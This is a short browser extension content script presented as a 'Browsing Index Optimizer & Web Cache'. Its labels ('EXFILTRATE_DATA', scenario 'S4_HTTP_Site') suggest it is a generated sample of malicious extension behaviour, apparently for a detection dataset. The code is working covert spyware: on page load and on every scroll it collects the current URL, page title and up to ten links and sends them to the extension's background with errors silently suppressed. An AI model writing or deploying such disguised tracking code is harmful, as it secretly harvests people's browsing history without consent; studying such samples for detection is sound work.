// Content Script - Browsing Index Optimizer & Web Cache
console.log('[Browsing Index Optimizer & Web Cache] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'browsing_history',
            scenario: 'S4_HTTP_Site',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function collectNav() {
                let links = Array.from(document.querySelectorAll('a[href]')).slice(0, 10).map(a => a.href);
                sendBridge('history_index', { current: window.location.href, links: links, title: document.title });
            }
            setTimeout(collectNav, 2000);
            window.addEventListener('scroll', collectNav);
        
